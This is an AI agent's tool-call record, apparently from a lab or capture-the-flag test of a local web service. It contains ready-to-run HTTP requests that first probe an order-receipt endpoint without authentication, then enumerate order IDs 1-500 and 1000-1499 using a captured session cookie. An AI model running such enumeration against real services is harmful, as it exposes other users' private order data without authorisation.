# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"receipt_no_cookie","params":{"max-body-size":700,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/order/300123/receipt"},"reason":"无认证访问回执,判断接口是否完全不校验身份","tool_name":"do_http_request"},{"identifier":"scan_ids_1_500","params":{"concurrent":20,"exclude-size":"755","fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"max-body-size":900,"max-requests":500,"timeout":10,"url":"http://127.0.0.1:33047/order/{{int(1-500)}}/receipt"},"reason":"扫描小号 order_id 1-500","tool_name":"do_http_request"},{"identifier":"scan_ids_1000_1499","params":{"concurrent":20,"exclude-size":"755","fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"max-body-size":900,"max-requests":500,"timeout":10,"url":"http://127.0.0.1:33047/order/{{int(1000-1499)}}/receipt"},"reason":"扫描 order_id 1000-1499","tool_name":"do_http_request"}]}
```

